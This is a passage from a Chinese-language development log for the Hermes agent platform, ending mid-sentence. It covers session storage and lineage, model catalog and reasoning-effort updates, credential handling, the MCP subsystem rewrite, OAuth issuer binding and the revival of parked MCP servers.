**防污染的三个细节，每个都有事故编号。** 一是血缘去重：每个会话沿 `parent_session_id` 走到根，压缩分裂出的会话链算同一次对话，不重复召回，同时用时间戳区分"压缩续链"和"subagent 委托"两种亲子关系。二是隐藏源：看板任务、subagent 运行、工具调用的会话对用户历史不可见——那不是用户想翻的东西。三是 cron 会话降级而非排除：定时任务积累大量重复词汇（项目名、日期、"session"），裸 BM25 下会淹没用户自己的会话，源码称之为"召回失明"（recall blindness，#19434）；降级保证 cron 内容在唯一命中时仍然可达，交互会话在同时命中时永远优先。还有一条纯成本的事故：读形态曾经会把归档的工具结果原样返回，一条 74K 字符的消息让一次读取把请求从约 50K token 撑到 89K（#69334）——"返回真实消息"和"无上限地返回真实消息"是两回事，每条内容的上限就是为此加的。

**第三方客户端不用再自己读状态库了**（commit id: 95973b、2216779700b、4d89901ef4f）。此前外部客户端的会话选择器必须直读状态库、把 Hermes 的列表与血缘规则复制进自己的实现；现在 `session.list` 支持 `workspace` 过滤并批量返回预览、末条回复、工作目录、分支与置顶标记（`gateway/session_listing.py:50` 的参数、`gateway/session_picker_fields.py:36` 的填充），新的 `session.transcript` 在压缩血缘上分页读取显示行——构建零 agent、不订阅任何调用方，复用会话恢复的读授权（`gateway/session_stored_reads.py:41` 每页上限 500 行、`:44` 每页 2 MiB）。它被定为唯一的存储读取面：游标永不返回空、携带分段与已覆盖行的状态；读取期间发生原地压缩、轮转、回退或改写，下一次请求回答 `reset: true` 让客户端从头再来——前向轮询语义（`gateway/session_stored_reads.py:508-511` 的子会话分支、`gateway/session_transcript_rows.py:25` 的交接行插位、`gateway/session_transcript_subagent.py:22`）；受委派的子会话按所有权规则可读（`tools/delegate_tool_sessions.py:15`、`:18`）。能力串 `session-transcript-v1`、`session-list-picker-v1` 随运行时描述宣告（`gateway/session_controls.py:560`）。

**每条消息一个带得走的身份。** 会话存储有消息身份机制（schema v31）：每条持久化消息有一个 `message_uid`（uuid4），首次写入时生成一次，此后每条 SQL 拷贝路径都带着走，发给模型服务商之前剥掉。为什么需要它？物理主键（messages.id）在每次拷贝时都会重新发号——就地压缩产生的世代副本、并发尾克隆、轮转子代都是如此，行号在恢复时也不保证还在。于是问题来了：上下文引擎（管理会话上下文状态的组件）如果在每条消息上存了自己的状态（比如"这条我处理过"），跨重启或跨压缩边界就找不到原来那条消息，只能靠"内容+时间戳"重新认行——内容会变（合并、折叠），时间戳会撞。身份机制把"认消息"从猜变成查：连续 user 消息合并时，幸存行保留自己的 uid，被吸收的 uid 记在 `_absorbed_message_uids` 里，谁被并进谁记录在案；工具调用和它的结果按"每次出现"发 uid，同一个调用被复制成多份时每次出现都有独立身份；老数据由 schema v31 在有界切片里回填，不是启动时一条巨大 UPDATE 把库锁住。列编解码收在新兄弟文件 `hermes_state_identity.py` 里。

身份机制也暴露过一个显示层的坑。就地压缩会把受保护尾部的那条消息往前带，包进一个"摘要载体"（summary carrier）里——先是上一回合的原文，再是压缩摘要；载体继承原消息的 message_uid，但显示读取把归档的原件和载体里那段文字各渲染一遍，`/compress` 之后和恢复会话时，同一条回复每个字出现两次（v0.22.3 发布前的端到端测试抓到的）。修法是让摘要载体与它 uid 对应的更早那行共享显示身份，最新的副本胜出；只对载体这样做，被裁剪的工具存根仍保留归档的完整输出可见（commit id: a59ed6，`hermes_state_messages.py`）；导出与转录列表同样只显示一次（commit id: c8aa61），判断规则收在一个辅助函数里（commit id: 5a282c）。

**历史清理的决定权在用户。** `sessions.auto_prune`（磁盘紧张时自动删旧会话历史）的默认值是 false——删历史是用户的决定。当初默认打开的理由也真实（state.db 会一直长到占满磁盘，#54189），所以配了一套"问一次"的机制：配置里没写这个键的安装上，磁盘告急（剩余低于 2 GiB，或剩余不足 10% 且少于 20 GiB）时各入口会问一次——经典 CLI 在启动时问 y/n，TUI 和桌面端每个 profile 弹一条常驻通知，网关问在该 profile 的主频道上、7 天内不重复；`/autoprune on|off|later|status` 在所有入口给出同样的答案，选 on/off 写入显式配置、从此不再问，选 later 顺延一周（commit id: 968c87）。

磁盘满时回复没存下来的情形也不再沉默（commit id: 0cdd55271ab、33d21fec4b2）。收尾 flush 在用户已经看到回复之后失败——回合照样报成功，退出摘要还打印 `hermes --resume <id>`，而存储转录里根本没有那条回复，下一回合从存储重载历史，回复再也回不来（实测：写满的 tmpfs 上 `chat -q` 打印了 resume 块，state.db 里只有用户行）。现在回合收尾在收尾 flush 一无所写时盖 `unsaved`（带存储原因）与警告，`message.complete` 把两个字段带给本地查看者，经典 CLI 在回复下方打印警告、该会话的退出摘要不再给 resume 命令；replay gap 之后从回执重建的完成同样把未保存注记与警告原样传递（commit id: 33d21fec4b2）。

**没有路由的存储聊天，只读也能打开**（commit id: 7525ed 起的一组修复）。存储里有一批会话行没有活着的路由：旧的 cron 任务、subagent 运行、未绑定 API 的调用、WebUI 和导入的行——此前打开它们一律报 not_found，历史等于看得见目录摸不着内容。现在 profile 所有者可以只读打开它们：提交被拒绝（错误类型 `session_read_only`），归档、固定、删除叶子消息照常可用，带子行的删除被拒。导入器也顺了路：Claude Code 与 Codex 的导入不再直接写 state.db，改走网关的 `session.mutate` import，新导入的会话是可续写的 cli 会话。

**聊天换了会话，旧会话去哪**（commit id: 29abd7 起的一组修复，`gateway/session_detached.py`）。一个消息平台的聊天（Telegram 群、Discord 频道）指名另一个会话——`/new`、`/resume`、`/branch`、一次交接、下一条入站消息点到别的会话——时，桌面端、网页或手机 app 上还开着的旧会话视图此前会变成只读（`session_superseded`），app 用户被锁在外面。维护者的裁决是不锁 app 用户，只要聊天收不到旧会话的回复即可。现在旧会话**脱离**（detach）：`detach` 把活着的会话从聊天的路由挪到一个以会话命名的键上（`agent:<ns>:detached:<session id>`），并把这个键固定在它来源的一个副本上（`SessionSource.detached_route`）；

从此它的回合、Stop 与控件只作用于这个会话，回复只到它的查看者，聊天只收新会话的回复。每一次路由变更都走这条路（commit id: 58eeea）：会话存储在路由指名新会话时统一宣告（`SessionStore.route_named`，`session_detached.py:141`），`/new`、`/resume`、`/branch`、上下文耗尽的自动重置、CLI 的 `/handoff` 不再各自处理——此前后两者换了路由却没脱离，app 在旧会话上的下一条提示跑进了新会话、回复还到了聊天。脱离后的会话不碰聊天的话题绑定（Telegram 话题的回合不再把聊天拉回旧会话），不伪造重置，重启后照常跑排队的提示（commit id: 226c9b）；

app 在它上面设的提醒、心跳与排队的后台结果跟着它走（commit id: 6ed6ad）；它上下文耗尽时没有路由可重置，回复里直接给出继续的办法（`/compress` 或 `/new`，（commit id: 24e3d0））。

另一头的问题是**没人看的会话怎么结束**（commit id: b1e7bd）：CLI、TUI、桌面端或 oneshot 会话的最后一个查看者消失而没留结束原因（终端被杀、连接断掉、网关停止）时，会话行此前永不结束，每次启动都要加载有史以来全部本地回执。现在网关装一个宽限计时器（`sessions.orphan_end_grace_s`，默认 300 秒，设 0 禁用），到点安装已持久化的待决关闭——会话行只在运行中的回合结算后才结束，回合与它的异步委托永不被打断。

**标题与压缩谱系的边界随后理清**（commit id: 5fe61d、8a8a8546dc、94bdfe8400、eb408a70c8、83db312aeb、57c9569047）。改名重定向到活尖之后，每个压缩段都能对那个尖改名，防覆盖的围栏因此覆盖整条谱系——拿着已结束段旧副本的客户端不再盖掉尖上更新的名字；经任何一段发起的改名推进整条谱系的 revision；谱系级的改名清除逐行走 `_set_session_title_in_transaction`，Bot Chat 守卫拒绝时整笔写入回滚——此前的裸 UPDATE 绕过守卫，隐藏的祖先丢了名字、机器人开起了新聊天；经已结束段的清除也清理列表上的回退名；改名释放出的名字保留自己的 revision 推进。CLI 侧配了一处：经典 CLI 终生持会话的创建 ID，压缩把活段与标题一起挪到新行，状态栏、字形布局顶线与 `/title` 从此读压缩尖上的标题。标题生成的失败也学会说话（commit id: 8abe5a、179c24c082）：截断的回复清理后剩不出可用标题时发出警告，警告指名真实的结束原因、不再把未经核实的截断当原因。标题的输入侧也有两条边界（commit id: 03e2c5c523b、b9106af1292）：手动附件的开头（没有粘贴预览）是从消息推标题的禁区——那是拖了一个文件进去，从消息推出"标题"只会用截断的文件路径命名会话（#92068）；带了粘贴预览的附件开头则相反，预览本身就是主题，领在标题输入的最前面。

Gemini 4 进了目录（commit id: 845acd、0eeb0f4adf、7fa511e403、5b3cb3059f、1b3035cdb0）：`gemini-4-neon` 带官方价格快照（每百万 token 输入 3 美元、输出 15 美元、缓存读 0.15 美元），`gemini-3.8-flash` 保持静默默认；Neon 与 Hydrogen 在 xhigh、max、ultra 档位映射到 xhigh，继承 1M 上下文、单请求 64K 上限、长解码续写与 Interactions API 路由。Vertex 配置应用同一套档位步骤，模型集合与档位步骤移到 `agent.reasoning_effort` 供两个配置共用，Argon 与 Carbon 仍封顶在 high（`agent/reasoning_effort.py:95`、`:97`）；Vertex 没有 `/models` 路由，选择器只显示静态列表，顺序镜像直连 Gemini 列表、`gemini-3.8-flash` 保持首位。

xhigh 及以上档位改按 `EFFORT_LADDER` 的位置选取，不再使用包含 `ultra` 的模块级集合——声明的线上档位集合不得包含内部档位 `ultra`。MCP 一侧也开了并行（commit id: 024bfc）：新增的 `_tool_call_scope` 让发现阶段仍在 RPC 锁之后准入，stdio、SSE 以及启用采样或 elicitation 的会话保持整段锁；只有同时满足"服务声明支持并行""传输是 Streamable HTTP""不是 SSE 回退""没有 elicitation 与 sampling"时，准入后才释放 RPC 锁、让同一服务器的调用重叠（`tools/mcp_tool_handlers.py:833`、`:893`）。

调用方策略、信任检查、超时与进行中调用的清理保持不变；采样与 elicitation 携带服务器级状态、默认开启，所以默认行为仍是串行，并行只在显式关闭这两项时生效。SSL 证书的处理也修了一处（commit id: bb19d8）：`SSL_CERT_FILE` 或 `SSL_CERT_DIR` 存在时返回平台的共享上下文，并把导出的证书包加载在平台存储之上、按联合键缓存以复用连接池——macOS 的 Security.framework 与 Windows 的 CryptoAPI 不读 OpenSSL 环境变量，此前这类平台的客户端会丢掉证书包。

推理档位的声明粒度随后落到了每个模型（commit id: 7e7f14a203、53b4aaafb7、16c326dd3e、4ff5bd5246、dc5648d2d4、5e0ea3a9fb、8eb6910366）。自定义端点的聊天模板只接受部分推理等级——llama.cpp 的 Qwen 模板只收 none/low/high/xhigh——每回合却收到 profile 默认的 medium，直接被服务商以 HTTP 400 拒绝，而且没有位置声明这个模型的等级表。config.yaml 现在支持 `providers.<name>.models.<id>.reasoning_efforts: [...]`（兼容旧的 `custom_providers[].models.<id>` 拼写，`agent/reasoning_effort.py:225` 的键路径文档）：解析器镜像 image_routing 的每模型能力解析——活路由 base_url 优先、其次具名路由；声明后入口钳制与线上发送都钳到该表，默认 medium 落到最近的更弱声明等级，未声明的路由维持全集。CLI `/reasoning` 与桌面菜单只列声明等级，会话报告钳制后的实际默认。代价是每模型查询要读一次配置（选择器负载改为一次读取共享快照），声明错误按 fail-open 记日志。

没声明的端点也能从错误里学出自己的等级表（commit id: 9f2d219a85f、01fba4679c5、14eb8344792、fb54707aad5）。vLLM 这类端点拒绝一个档位时，400 响应体里会列出自己接受的档位：解析只认带引号的 `"supported"` 键与完整的档位词，散文里的相似词不误收；收到这样的列表就按它修正该路由声明的档位集合，同一个请求按 `EFFORT_LADDER` 的位置钳到最近的声明档位重试一次，回合不必失败；列表里的档位服务器仍拒绝时，放弃 reasoning 字段让回合以无思考档回答。放弃的判定收得很细：只有档位本身被拒（拒绝的是钳制结果）才丢弃 reasoning，钳制前的更低档位被拒时保留原值继续试。

图像路由对 Nous 的视觉能力查询也有了自己的来源（commit id: c5331d、aff0a77926、4d52889994）：`nous_model_supports_vision`（`hermes_cli/models_reasoning_caps.py:317`）从 Portal 的 `/v1/models` 目录读取 `supports_vision`，目录未记录该字段时允许一次重新拉取；判定只对当前凭证指向的 Portal 生效，`--base-url` 指向 staging 或代理时返回 unknown、自动模式继续用文本描述图片，首次读取的锁按 profile home 分开。Portal URL 在运行中改变时清掉该 profile 的目录缓存、失败标记与"已读过视觉"标记，避免重登录到另一个端点后仍按旧端点的模态信息发图。

**凭据只走请求头。** Anthropic 的上下文长度查询此前只排除一种 OAuth 令牌前缀，其余 OAuth 凭据被当作 API key 发出去、必然被拒；现在统一用消息客户端那套 OAuth 判定（JWT、特定前缀、Console 键族之外的 `sk-ant-` 前缀），Console 键族照旧查询（commit id: f51520，`agent/model_metadata.py:1632-1641`）。Gemini 的 free 层级查询与仪表盘的密钥校验此前把密钥放在查询串里——那是唯一会进 URL、可能被前置中继写进访问日志的位置；现在都改成请求头、不带查询参数，无法放进头的非 ASCII 密钥在界面按"无法连通该提供方"回答（commit id: d02d44，`agent/gemini_native_adapter.py:198-207`、`hermes_cli/web_routers/config_env.py:387`）。目录侧把 Gemini 4 的 Neon、Hydrogen、Carbon 加进 Nous Portal 与 OpenRouter 的策划清单（commit id: 9f89e8、bb89ad1a6b）；Solstice 的硬编码回退列表同样加入三者，Hydrogen 放在首位成为新用户默认模型，轻量版留在最后作为额度储备（commit id: fa537e）。

## 模型接入与多路复用

**模型目录与"原样保留"。** Hermes 维护一张预置模型目录（`hermes_cli/model_catalog.py` 等）：各家模型叫什么、上下文多长、什么能力。用户用 `hermes model` 选模型时就在跟它打交道。这里有一条被真实事故换来的规矩：用户输入的模型 ID 在目录里找不到时，系统**只给相似名字的建议，绝不擅自改写**。旧代码做过模糊纠正，把 `deepseek-v4.1-flash` 自作主张换成目录里的 `deepseek-v4-flash`，结果模型不对、回答不对，用户还蒙在鼓里。现在的规则：用户明确指定的值一个字都不动，直接发往服务商，模型不存在时由服务商的 400 报错揭示合法 ID 列表。同一思路的另一面是"回到默认"也要有正式入口（commit id: 5bb7bd、66c48cb158、65effb1e9f）：会话里用 /model 换过模型后，覆盖被持久化，此后配置里的默认模型怎么改都被它遮住，此前唯一的回头路是 /new，而 /new 连对话一起丢。`/model reset` 清掉会话级覆盖、保留历史：解析器把 reset 当独立请求类型，故意不给 default 起别名——MoA（Mixture of Agents，多模型协作）的默认预设名字就叫 default，`/model default` 仍解析到那个预设；

模型目录的刷新从定时器改为按打开刷新（commit id: ea9b257afd3）：此前每台运行中的网关每 20 分钟重新下载目录清单与约 686 KB 的 OpenRouter 模型列表——无论有没有人打开 /model、无论 profile 用不用 OpenRouter，multiplex 下还只刷启动 profile 的缓存；定时器删除，选择器打开时各自重校验陈旧副本（清单走 get_catalog 的后台刷新、OpenRouter 用户的列表走行级缓存刷新、Nous 推荐走自己的 10 分钟 TTL），`refresh_catalogs()` 只保留强制拉取。

目录与语音面的默认值随后各有更新。目录侧：`deepseek-v4.1-flash-1214`（带日期的 v4.1-flash 快照，Cloudflare 成为除 DeepSeek 自有端点外的第二个 OpenRouter 供应商）进 OpenRouter 与 Nous 策划清单、排在 1017 快照之上（commit id: 301954928a2）；GPT-6.3 Astra 的原生音频在全部线路与表面打通（commit id: d569a99e186）——Chat 线格式转换器此前学会了发用户音频，但主循环预检还在对 user 消息报"不支持 input_audio"、把整条请求拒掉，工具结果里的音频一律换成省略注记，保存的会话行把音频无声丢掉；现在预检按转换器同样的方式验证，工具结果音频在 ChatGPT Codex 后端照发（Codex CLI 本来就发），其他 Responses 路线保持省略注记，保存历史里的音频留下"[audio omitted: not kept in saved history]"占位——恢复的模型不会装作听过这段。语音侧：GPT-Live（OpenAI 的实时语音会话）先接进了 Nous 额度（commit id: 5b7f3132bde）——付费 Nous 账号不绑 ChatGPT 登录或 OpenAI key 也能跑实时语音，会话建在工具网关的 openai-live 路线上，网关的 402/403/429 变成面向用户的拒绝原因，挂断时释放会话做精确计费；随后登录 Nous 就让 GPT-Live on Nous 成为实时语音的运行时默认（commit id: 1f8241fb83e）：auto 的凭据链按 Nous 登录（有付费访问）→ ChatGPT 登录 → OpenAI key 排序，一条凭据被拒时换下一条并通告来自哪条，运行时默认不写配置、登出即退回原选择，免费 Nous 账号不服务实时语音、呼叫按钮不激活。

真有裸 ID 叫 reset 的模型用 `vendor/reset` 仍能选到（`hermes_cli/model_switch.py:578-582`）。网关侧先把持久化的覆盖加载进内存再清——否则重启后会出现回复说"没有覆盖"、存储在下一条消息时又把它复活（`gateway/slash_commands_model.py:661-663`）；下一回合在用户消息前垫一句"模型已从 X 换回默认 Y"，不碰系统提示词、不破坏角色交替（`gateway/run_turn_runner.py:873-878`）。Ink TUI、桌面端把 /model 作为 `session.mutate` 直接发给会话属主，前两个处理器看不到，reset 一度被当成模型名冻进策略、服务商收到 `model: reset`；

现在属主把它当"选择所属 profile 现读的配置模型"，已在默认模型上就返回 noop（`gateway/session_mutation_model.py:187-191`）。目录随后跟进了 Anthropic 的新一代：Claude Fable 5.2 与 Mythos 5.2 进定价表（`agent/usage_pricing.py:202` 的 `_FABLE_5_2`——每百万 token 输入 $8、输出 $40、缓存读 $0.20、缓存写 $10.00；

1M 窗口的长上下文档翻倍，`:356` 的第二张表），1M 上下文进窗口表（`agent/model_metadata.py:298`），两个名字进 fast mode 白名单（`:407`）；思考相位也更重（`agent/reasoning_timeouts.py:33-35` 的注释——Mythos 系命名模型的思考比数字系更重），过时检测器不再把重思考误判成停滞。目录随后跟进了 OpenAI 的这一代：GPT-6.2 Astra 与 Sol 进模型元数据与定价表（commit id: 786314），GPT-6.2 Fast 按自己的费率计、Codex 资格照表格判定（commit id: 1a8315）；

这一代的 Codex 选项要求经过验证的发现才出现（commit id: 444a6b），未发现的选项不进桌面端与 ACP（commit id: 864fd5），ACP 与桌面端尊重解析后的 Codex 身份（commit id: 730d59），free 计划保留 Codex 备选（commit id: a312ae），隐式的 OpenAI 默认值保持成本安全（commit id: e3a4eb）。目录随后又跟了一代：GPT-6.2 Astra 与 Sol（含 Pro）上架 OpenRouter 与 Nous Portal（commit id: 4c680f）。上下文窗口元数据与厂商文档核对（commit id: 59ba55、59ca6bc2b3、0bccf86152、b220d3e514、83ee3c20b0）：gpt-5.6、grok-4.7、grok-4.20、GLM-5.3（回退值定为 1,048,576）、Claude Haiku 5.5（1M）；Codex 的 900K 大上下文选项随后改由账号目录驱动（commit id: 2d0d13951e）：此前每出一个新 Codex 模型都要改一次代码，它的 `-900k` 选项才出现，桌面端还把同一个模型列两遍。现在一条规则管两头（`agent/model_metadata.py:1699` 的 `codex_extended_window`，选择器合成与上下文 budget 都用它）——账号自己的 Codex 目录发布的 `max_context_window` 大于 `context_window` 时给出扩展窗口，budget 取 min(900K, 目录值)，按凭据与端点从既有目录缓存读取；两窗口相等、缺失或畸形时不提供也不报错，隐藏行没有选择器条目。旧的按模型 allowlist 只留作离线回退，保存的 `-900k` 选择继续解析、继续发送裸 slug。桌面端把同模型的两行折成一行：Options 弹出层里与 Thinking / Fast / Daybreak 并排多了一个"<尺寸> context"开关（显示目录里的真实 budget，比如 872K），经会话作用域的模型选择在两个 id 之间切换；subagent 路由编辑器同样折行，按路由存 `-900k` id。

xAI 上废弃遗留的 2M 缓存；NanoGPT 改从详细的 /models 接口取窗口。目录的可用性检测与运行时从此用同一把钥匙（commit id: 5916b7 起 7处）：检测此前可能拿一把运行时根本不会用的密钥去试端点，结论与实际请求两说——现在检测主端点用运行时实际发送的那把密钥、选中的池条目、模型块里第一把可用凭据，带凭据来源时不附带已保存密钥，池中无密钥的选项检测时保持无密钥，模型信息检测的密钥查找随检测一起限定范围。Nous 登录令牌按各自到达的时间判定（commit id: 7c7daa、e99cd6be00），本机时钟偏快的电脑不再丢掉新鲜的登录。

没有常驻 agent 的会话（网关重启后重开、或已被回收）此前上下文表只剩累计用量计数、没有窗口，状态条退化成裸 token 总数，要等下一次回合重建 agent 才恢复。现在上下文解析器有了离线模式（commit id: e9a35d70f1、8adea72275、8ad4837eb0、394db8ec4d）：一个作用域开关内，所有触网的解析步骤标记为离线时直接跳过——不发请求、不记失败冷却、不写负缓存也不落告警（`agent/model_metadata_http.py:19` 的 `offline`、`:39` 的 `offline_skip`）；空闲表用会话自己的 config 与模型走一遍离线解析，拿到本地可知的窗口后把存储的用量读数对窗口画出占用条，打开时不刷新凭据、不发起任何网络检查（`gateway/session_tui_reads.py:221`、`:252-268`）。

**空闲窗口读数只为确知的路由给出。** 自定义端点的上下文窗口此前靠猜：窗口大小可能从另一个端点或目录条目继承过来，画出的占用率失真。现在仪表只为当前路由确知窗口的条目给读数，自定义端点显式设置 `context_length`（含显式 null 清除）才参与计算，Dashboard 的 Custom Endpoints 页展示并允许清除运行时实际读取的 pin（`hermes_cli/models.py:1662` 附近的路由判定；commit id: 7e3c0629cb、400d4920ca 等）。

**模型即插件。** 每家服务商是一个插件，住在 `plugins/model-providers/` 下，按统一接口实现。新接一家服务商不碰核心代码。配套还有成本守卫（防止单次任务烧穿额度）和凭据池（多把密钥轮换、按健康度调度）。提供方插件的停用与启用随后跟上了运行中的变化（commit id: 82f016、8bc11560a5）：被 `plugins.disabled` 列出的提供方插件，用户在运行中的网关或桌面后端把它启用后仍然缺席——目录层只在插件文件的修改时间变化时重扫，启用插件只改 config.yaml；现在目录层记住自己扫描时所见的停用集合，选择变了就在下一次周期检查时触发重扫（`providers/__init__.py:621` 的记录、`:491-496` 的判定），而且只有扫描确实跳过了插件才去读停用清单（`:473`）——配置没变时的周期检查不再白付一次读取。

**MCP 子系统整体重写了一遍。** 旧实现是 `tools/mcp/client.py` 里约 20 个模块级全局变量加 23 个文件，目录里还带一份 66 个条目的内置 MCP 目录随仓库分发。现在内置目录整个删除（运行时不再读它，已安装的服务器继续从 config.yaml 的 `mcp_servers` 加载，commit id: a789234d31、61765a9684），全局状态收进 `models.py:28` 的 `MCPRuntimeStore` 一个带类型的数据类，文件数压缩到 16 个（connection、manager、policy、runtime、models、transport、schema、handlers、errors、events、elicitation 加 auth/ 四件）。安全默认值跟着收紧：trust 字段归一为二值，只认 `None` 或 `"full"`，其余一律按不可信处理——没显式声明可信的服务器默认不可信（`tools/mcp/models.py:438` 的归一、`:532` 的调用点，commit id: f9660bdf14）；策略抽成独立的 fail-closed `policy.py`，审批系统不可用时直接拒绝并说明原因，`RetrySafety` 三级（pre_dispatch / safe_read_only / unsafe_no_replay）决定一个错误之后能否原样重放（`tools/mcp/policy.py:37`、`:57`、`:224`，commit id: 60c82ecbb0）。协议协商改为 SDK v2 的 `server/discover` 先行、404 时回退旧版 `initialize`，服务器以旧版本应答时按它提供的版本补完握手（`tools/mcp/connection.py:997`、`:1008-1011`）。stdio 启动前的 OSV 恶意包预检改为一次批量查询预热，软硬两档 TTL（固定版本 24 小时/48 小时，未固定 1 小时/6 小时），并发请求合并成一次、失败时 HTTP 批量回退逐包查询且已缓存的恶意判决不降级（`tools/mcp/transport.py:677`、`:333-341`，commit id: d68ca7c69b、0c6c91e3d7）。mTLS 的 SSLContext 构建交给共享的 `agent/ssl_verify.py`，缺显式 CA bundle 时 fail-closed（commit id: 7c9ebc1dfc、d43602ad7b）。运维入口是一个 `hermes mcp` 子命令（add/remove/list/get/test/configure/login/logout/enable/disable，`hermes_cli/subcommands/mcp.py:21-66`，commit id: 04cd5a8fd3）；Microsoft Entra 的 OIDC 发现支持 `{tenantid}` 模板的 issuer（commit id: cc8c988a99、4631819f39）。

连接管理界面拿到了统一的安装流程（commit id: 322b7d71e58 起 6处）。`manage_connections` 里的普通 MCP 安装是一条端到端路径（`tools/connectors/mcp_ops.py:166` 的 `probe_and_commit_plain_install`）：先在绑定 profile 秘密作用域的临时环境下探测服务器可达与工具清单，探测通过才提交环境密钥、保存配置（可疑的 command/args 配置在保存一步被拒）并同步运行时；安装结果是单一的 `McpInstallOutcome` 形态（`:46` 的 frozen dataclass，commit id: fdaf4ba4ff5），进行中的注册有等待与超时语义，探测到什么、装没装上、失败原因各自独立报告。OAuth 完成后一次性调和待处理的配置更新并唤醒停放的服务器（commit id: d3fb047471f）；注册对 disable/remove 串行化并在完成后复查已保存配置，读到的与写的不一致就按现状重挂（commit id: 2cc06fdc8a1）。

MCP 服务器也可以给自己的工具标价（`tools/mcp_tool_costs.py:1-9`）：配置里 `mcp_servers.<name>` 下的 `tool_costs`、`spend_limit`、`cost_unit`（便携包写在 `extensions...servers.<name>.costs`），声明每个工具一次调用要花多少、一个聊天最多花多少。审批提示里写明这次调用的代价和聊天里已累计的总额；一次会越过 `spend_limit` 的调用，即使在 `trust: full`（完全信任）的服务器上也要显式询问，无人值守的场景直接拒绝、不派发。计数按"聊天 × 按档案隔离的服务器键"记，只统计真的派发了的调用，没到服务器的调用会退还；数字是服务器自己声明的估算（区间取上限），不是厂商账单。没声明任何价目的服务器行为完全不变。几个边角都有处理（commit id: c79934、ce18aafe01）：压缩或 `/branch` 换了会话 ID 时总额跟着走——继续着的聊天不该重新拿一份额度；同一聊天的花费询问串行执行、每次现读总额，并行的调用能看到前一次批准已记上的数，两条一样的询问也不会合并成一次回答放行多笔；一个进程里每个 cron 运行各有自己的总额（此前共享一份，一个任务花完把下一个也挡住）；总额永不清理——忘了的总额会悄悄把额度续上。

两个调用面的边角随后各有处置（commit id: 0551e77dbc1、4bf0ba640f7）。借用侧：活着的已采用服务器算作已连接，借用方工具设置的任何变化都不会再触发发现——现在重载时经既有的作用域恢复路径重新发布借用方的视图，删掉新视图不再包含的已注册工具、恢复共享的短工具集别名，属主的会话保持不动。计费侧：OAuth 重发丢掉响应时，这次调用的花费保持入账——请求确实到达过服务器，丢响应只丢确认。

MCP OAuth 的发现对现实世界的拼写宽容了一格（commit id: a060d6）：RFC 8414（OAuth 授权服务器元数据的发现规范）的 issuer（签发方标识）此前按精确字符串比较，而公布出来的标识与元数据文档各保留各的拼写——库里的 URL 类型带根路径斜线，文档保留运营者的写法，`https://otter.ai` 的文档对 `https://otter.ai/` 的期望值被拒、发现永远完不成。现在两边只差尾部斜线时接受，其余差异照旧拒绝。服务器的健康状态也学会说"停放"（commit id: 3169ce）：连接成功过、断开、重连耗尽后进入停放（parked，暂时不再重连的状态）的服务器没有连接错误记录，状态接口此前报它"已配置"，桌面端的健康巡检（如今读这一个状态源）对真实的远端故障沉默；现在非存活且有停放原因的服务器报 failed，从未尝试过的保持"已配置"。

停放的行为随后细化（commit id: c28fa1 起 4处）：单实例的 stdio 型 MCP 服务器连接失败时安静驻留、不再自动反复重连；从未连成的驻留服务器每次唤醒只检测一次；例行发现按驻留连击每次只唤醒一次；重新登录能在一次复活失败后唤醒 OAuth 驻留的服务器。发给模型之前的工具元数据清理链路也补了一串边界（commit id: 4ed1b5 起 6处）：不可见 Unicode（标签区字符等）从每个元数据字符串清洗掉（`tools/ansi_strip.py:74` 的 `strip_unicode_tags`）；schema 文本清洗时工具名与 enum 值保持精确（commit id: a47ece）、`dependentRequired` 与 `discriminator` 里的属性名字符串不误伤（commit id: c72161）、每个名字到 schema 的映射都过一遍清洗（commit id: b47ec0）、键名长得像 schema 关键字也照样清理 examples 与 defaults（commit id: 4a62d1）、清洗只动正文与描述、服务器名的匹配保持精确（commit id: 9bd4f7）——清理是把给模型看的文字洗干净，Clean 的对象判断错一次，工具的名字就调不回来了。

OAuth 的 PKCE 登录（Authorization Code 加 PKCE 校验的浏览器授权流程）收敛成一个声明式引擎（commit id: 4ee901f99f、67f0bdc592、a5c0bee30a、98eedff065、1c1d834d96、c67a19b24a、2e9a300a73、0609fe74eb）：`hermes_cli/auth_oauth_pkce_plugin.py:446` 的 `PKCELoopbackSession` 是唯一一份实现——监听器、校验值、state、authorize URL 与等待循环都在里面，命令行的 `login()` 与应用内的 `start_pkce_session()` 只剩各自的打印与浏览器打开动作；提交与回调 scoped 到拥有 profile、完成判定只有一份；凭据保存在 sessions 锁外进行，重复的回调没有 PKCE cookie 也能识别并指回应用。

**配置了静态 OAuth 客户端的 MCP 服务器，客户端凭据绑定到授权服务器。** 用户在 `mcp_servers` 里给服务器配静态 `oauth.client_id/secret` 时存在服务端混淆风险（confused deputy，攻击者让自己的授权服务器冒充合法服务器、骗走客户端凭据）：同一个 client secret 可能被发给攻击者控制的另一台授权服务器。现在每次发现授权服务器元数据时记录 issuer 并与配置客户端绑定（`tools/mcp/auth/storage.py:424` 的 `write_configured_client_info`、`tools/mcp/auth/coordinator.py:290` 的 `bind_issuer_from_context`）：绑定成立后，刷新与令牌交换绝不把 configured secret 发往绑定点之外的服务器；发现失败时保留存量授权、令牌到期前才重查发现；device flow 的令牌记录 issuer；`mcp remove` 的语义变为重置绑定；登录过的历史证据永不覆盖显式绑定，绑定写入全程持锁（`tools/mcp/auth/storage.py:472` 的 `configured_client_issuer`、`coordinator.py:616` 的归属拒绝告警）。配套两处：元数据缓存过期时的授权拒绝先重新拉取元数据；MCP 工具调用支持 `InputRequiredResult` 往返回答（commit id: c782bee6e9、8e376cd63d 等）。

停放的服务器怎么醒来也补齐了（commit id: e4a266ea37、193fa43075、4349d83d43、0b3b09d17f、809ce7cd03）：连接失败或凭据被拒的服务器任务停在 park 态，注销工具、按退避节奏自动尝试唤醒，日志对重复的 park 行去重；唤醒前检查三件事——服务器仍在配置且启用（被禁用就暂停唤醒尝试直到恢复）、header 凭据被拒且连接输入未变就跳过连接、显式 `reload.mcp` 或重连请求到来时先协调禁用的服务器再唤醒 park 的任务。唤醒成功打 "revived — state: parked → connected"；被拒的 header 凭据在 SSE 与 stateless 连接上同样 park（`tools/mcp/connection.py:528` 的 `_park`、`:358-363` 的 revive、`tools/mcp/manager.py:950` 的 `wake_disconnected`）。停放复活随后接进了调用路径（commit id: c7f4f872e8）：协议切换暴露出 Streamable HTTP 服务器在调用中途、发 HTTP 头之前崩溃的四类竞态，修复群里就有按需唤醒——模型调一个属于停放服务器的工具时，`try_revive_parked_tool`（`tools/mcp/manager.py:906` 起）先查采用者会话的预唤醒授权与停放拒绝原因、再看熔断器，然后等待一次限时的唤醒；重连成功就恢复注册并放行调用，失败则如实回复"服务器暂断连且未能重连，不要立即重试"。分类也变细：连过一次、现在在会话之间降级的停放是环境性的、会自愈；从未连上（地址错、凭据是别的 